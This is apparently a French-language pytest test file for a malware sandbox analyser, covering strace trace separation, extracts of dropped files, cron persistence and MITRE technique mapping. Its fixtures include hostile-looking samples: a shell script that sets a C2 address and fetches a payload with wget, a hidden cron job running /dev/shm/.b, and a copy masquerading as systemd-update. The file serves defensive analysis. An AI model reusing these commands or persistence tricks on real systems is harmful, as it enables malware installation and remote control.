# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""#4631 : charges tracées en entier (trace hôte strace -f), extrait de chaque fichier déposé, contexte cron et
persistance. Données calquées sur les passages réels gk6 20261209233642-f79cc6cb et 20261209234953-2c158431."""
import io
import os
import subprocess
import sys
from pathlib import Path

import pytest

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(PKG.parents[1] / "common"))
from sas_banc import analyste, extraits as ex, passage, traces  # noqa: E402

CTL = PKG / "sbin" / "secubox-sas-bancctl"
NOM = "banc-20261209120000-0123abcd"

HOTE = "\n".join([
    '100 1765323402.000001 execve("/usr/bin/lxc-attach", ["lxc-attach", "-P"], 0x1 /* 1 vars */) = 0',
    '100 1765323402.000002 clone(child_stack=NULL, flags=SIGCHLD) = 101',
    '101 1765323402.000003 execve("/bin/busybox", ["/bin/busybox", "sh", "-c", "cd /tmp || exit 1; exec \\"$0\\"",'
    ' "/usr/lib/banc/aarch64/sh"], 0x2 /* 0 vars */) = 0',
    '101 1765323402.000004 execve("/usr/lib/banc/aarch64/sh", ["sh", "-strace", "-E", "QEMU_STRACE=1",'
    ' "/bin/busybox", "sh", "/tmp/banc/x"], 0x3 /* 0 vars */) = 0',
    '101 1765323402.000005 clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID|SIGCHLD <unfinished ...>',
    '102 1765323402.000006 execveat(3, "", ["tr", "-d", " "], 0x4 /* 0 vars */, AT_EMPTY_PATH <unfinished ...>',
    '102 1765323402.000006 <... execveat resumed>) = 0',
    '101 1765323402.000007 <... clone resumed>) = 102',
    '102 1765323402.000008 exit_group(0) = ?',
    '101 1765323402.000009 clone(child_stack=NULL, flags=SIGCHLD) = 103',
    '103 1765323402.000010 setsid() = 103',
    '103 1765323402.000011 connect(4, {sa_family=AF_INET, sin_port=htons(9111), '
    'sin_addr=inet_addr("10.101.0.1")}, 16) = 0',
    '103 1765323402.000012 openat(AT_FDCWD, "/tmp/.bot.lock", O_WRONLY|O_CREAT, 0644) = 5',
])
QEMU = ('5 clone(0x11,child_stack=0) = 23\n23 execve("/proc/self/exe",{"tr","-d"," ",NULL}) = \n'
        '5 exit_group(0)\n')


def test_separer_distingue_qemu_et_hote():
    q, h = traces.separer(QEMU + HOTE)
    assert q.startswith("5 clone(") and "1765323402" not in h and h.startswith("100 execve(")


def test_charge_native_et_demon_traces_par_l_hote():
    secs = traces.sections(QEMU, {}, {}, HOTE)
    genres = [(s["genre"], s["trace"], s.get("programme")) for s in secs]
    # la charge /proc/self/exe n'est plus « absente » : tracée par l'hôte, programme « tr »
    assert ("charge", "absente", None) not in [(g, t, None) for g, t, _ in genres]
    tr = [s for s in secs if s["genre"] == "charge"]
    assert len(tr) == 1 and tr[0]["chemin"] == "/proc/self/exe" and tr[0]["trace"] == "hote"
    assert tr[0]["programme"] == "tr" and tr[0]["appels"] >= 2
    emu = [s for s in secs if s["genre"] == "emulateur"]
    # le démon (après setsid, fd fermés) reste suivi côté hôte : connexion et création vues
    assert emu and emu[0]["setsid"] == 1 and "10.101.0.1:9111" in emu[0]["connexions"]
    assert "/tmp/.bot.lock" in emu[0]["crees"] and emu[0]["chemin"] == "/bin/busybox"


def test_sans_trace_hote_charge_reste_absente():
    secs = traces.sections(QEMU, {}, {})
    assert [s["trace"] for s in secs] == ["qemu", "absente"]


def test_drainer_separe_les_flux(tmp_path):
    src = io.BytesIO((QEMU + HOTE + "\n").encode())
    eq, eh = {"octets": 0, "tronque": False}, {"octets": 0, "tronque": False}
    passage._drainer_trace(src, tmp_path / "s.txt", tmp_path / "h.txt", 1 << 20, eq, eh)
    assert (tmp_path / "s.txt").read_text() == QEMU
    assert (tmp_path / "h.txt").read_text().count("\n") == HOTE.count("\n") + 1
    src = io.BytesIO((HOTE + "\n").encode())
    passage._drainer_trace(src, tmp_path / "s.txt", tmp_path / "h.txt", 100, eq, eh)
    assert eh["tronque"] and (tmp_path / "h.txt").stat().st_size == 100


def _ctl(tmp_path, strace: bool, *args):
    r = tmp_path / "essai"
    (r / "bin").mkdir(parents=True, exist_ok=True)
    (r / "data/lxc/sas-banc-clones" / NOM).mkdir(parents=True, exist_ok=True)
    (r / "bin/lxc-attach").write_text('#!/bin/sh\nprintf "%s\\n" "$@"\n')
    (r / "bin/lxc-attach").chmod(0o755)
    if strace:
        (r / "bin/strace").write_text('#!/bin/sh\necho STRACE; printf "%s\\n" "$@"\n')
        (r / "bin/strace").chmod(0o755)
    env = dict(os.environ, SECUBOX_SAS_BANC_ESSAI=str(r))
    return subprocess.run([str(CTL), *args], capture_output=True, text=True, env=env)


@pytest.mark.skipif(os.geteuid() == 0, reason="mode essai refusé sous root")
def test_ctl_executer_sous_strace_hote(tmp_path):
    a = _ctl(tmp_path, True, "executer", NOM, "arm").stdout.splitlines()
    assert a[0] == "STRACE" and "-f" in a and "-ttt" in a and a[a.index("-o") + 1] == "/dev/stderr" and a[a.index("--") + 1] == "lxc-attach"
    assert a[a.index("-u") + 1] == "1000" and "/usr/bin/qemu-arm-static" in a
    # seul executer est tracé : tuer/relever/deposer jamais
    assert _ctl(tmp_path, True, "tuer", NOM).stdout.splitlines()[0] == "-P"


def test_cron_contexte_reel():
    textes = {"/tmp/.cron": b"*/5 * * * * /dev/shm/.b  >/dev/null 2>&1\n"}
    c = ex.cron(textes, {"/tmp/.cron", "/dev/shm/.b"})
    assert c == [{"fichier": "/tmp/.cron", "ligne": "*/5 * * * * /dev/shm/.b  >/dev/null 2>&1",
                  "planification": "*/5 * * * *", "frequence": "toutes les 5 minutes",
                  "commande": "/dev/shm/.b  >/dev/null 2>&1", "cible": "/dev/shm/.b", "cible_deposee": True,
                  "installee": False, "technique": "T1053.003"}]
    assert ex.frequence("@reboot") == "à chaque démarrage" and ex.frequence("30 3 * * *") == "chaque jour à 03:30"
    sysc = ex.cron({"/etc/cron.d/x": b"# c\n0 * * * * root /lib/systemd/systemd-update\n"}, set())
    assert sysc[0]["cible"] == "/lib/systemd/systemd-update" and sysc[0]["installee"]
    # un texte quelconque avec des nombres n'est pas une ligne cron
    assert ex.cron({"/tmp/note": b"1 2 3 4 5 bonjour\n"}, set()) == []


ELF = b"\x7fELF\x02\x01\x01" + b"\x00" * 9 + b"\x02\x00\xb7\x00" + b"\x00" * 44 + b"/etc/cron.hourly\x00wget ok\x00"


def test_extrait_de_chaque_fichier():
    fichiers = [{"zone": "tmpfs", "chemin": "/tmp/.cron", "taille": 41, "sha256": "a"},
                {"zone": "tmpfs", "chemin": "/dev/shm/.b", "taille": len(ELF), "sha256": "e"},
                {"zone": "tmpfs", "chemin": "/tmp/.systemd", "taille": len(ELF), "sha256": "e"},
                {"zone": "tmpfs", "chemin": "/tmp/.bot.lock", "taille": 0, "sha256": "v"},
                {"zone": "tmpfs", "chemin": "/tmp/banc/r1", "taille": len(ELF), "sha256": "e"},
                {"zone": "rootfs", "chemin": "/var/cache/x", "taille": 9, "sha256": "z"},
                {"zone": "tmpfs", "chemin": "/dev/shm/.d", "taille": 40, "sha256": "d"}]
    contenus = {"/tmp/.cron": b"*/5 * * * * /dev/shm/.b\n", "/dev/shm/.b": ELF,
                "/dev/shm/.d": b'#!/bin/sh\nC2="203.0.113.9"\nwget http://203.0.113.9/x\n'}
    e = {x["chemin"]: x for x in ex.extraits(fichiers, contenus, {"e": ELF})}
    assert "/tmp/banc/r1" not in e and len(e) == 6
    assert e["/tmp/.cron"]["genre"] == "texte" and e["/tmp/.cron"]["lignes"] == ["*/5 * * * * /dev/shm/.b"]
    assert e["/tmp/.systemd"]["genre"] == "elf" and "aarch64" in e["/tmp/.systemd"]["lignes"][0]
    assert any("/etc/cron.hourly" in x for x in e["/dev/shm/.b"]["lignes"])
    assert e["/tmp/.bot.lock"] == {"chemin": "/tmp/.bot.lock", "genre": "vide", "taille": 0, "lignes": ["vide"],
                                   "zone": "tmpfs", "sha256": "v"}
    assert e["/var/cache/x"]["genre"] == "non_releve"
    d = " ".join(e["/dev/shm/.d"]["lignes"])
    assert "203.0.113.9" not in d and "<ip>" in d and d.startswith("#!/bin/sh")


def test_persistance_systemd_update_et_analyste():
    fichiers = [{"chemin": "/dev/shm/.b", "sha256": "f2"}, {"chemin": "/tmp/banc/r1", "sha256": "f2"},
                {"chemin": "/lib/systemd/systemd-update", "sha256": "f2", "zone": "rootfs"}]
    cron = ex.cron({"/tmp/.cron": b"*/5 * * * * /dev/shm/.b >/dev/null 2>&1\n"}, {"/dev/shm/.b"})
    pc = ex.persistance([fichiers[2]], fichiers, cron, {"/dev/shm/.d": b"cp .b /lib/systemd/systemd-update\n"})
    assert pc[0]["technique"] == "T1036.005" and "systemd-update" in pc[0]["nature"]
    assert pc[0]["copies"] == ["/dev/shm/.b"]
    assert "cron /tmp/.cron : toutes les 5 minutes" in pc[0]["lanceurs"] and "cité par /dev/shm/.d" in pc[0]["lanceurs"]
    a = analyste.analyser({"cron": cron, "persistance_contexte": pc}, None, kb={"exploits": []}, kev=None)
    t = {x["id"]: x for x in a["techniques"]}
    assert "toutes les 5 minutes" in t["T1053.003"]["preuves"][0] and "T1036.005" in t
